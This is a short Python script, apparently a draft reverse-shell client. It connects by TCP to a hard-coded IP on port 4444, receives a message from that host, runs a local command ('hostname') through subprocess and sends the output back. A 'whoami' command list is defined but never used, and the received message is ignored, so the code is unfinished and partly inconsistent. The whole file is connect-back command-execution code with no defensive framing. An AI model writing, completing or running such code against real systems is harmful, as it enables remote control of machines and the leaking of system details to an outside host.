import socket
import subprocess

COMMAND = ["whoami"]

HOST = "192.168.20.21"
PORT = 4444

command = "hostname"


client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect((HOST, PORT))

response = client.recv(1024).decode().strip()

result = subprocess.run(
    command,
    capture_output=True,
    text=True
)

output = result.stdout or result.stderr

client.sendall(output.encode())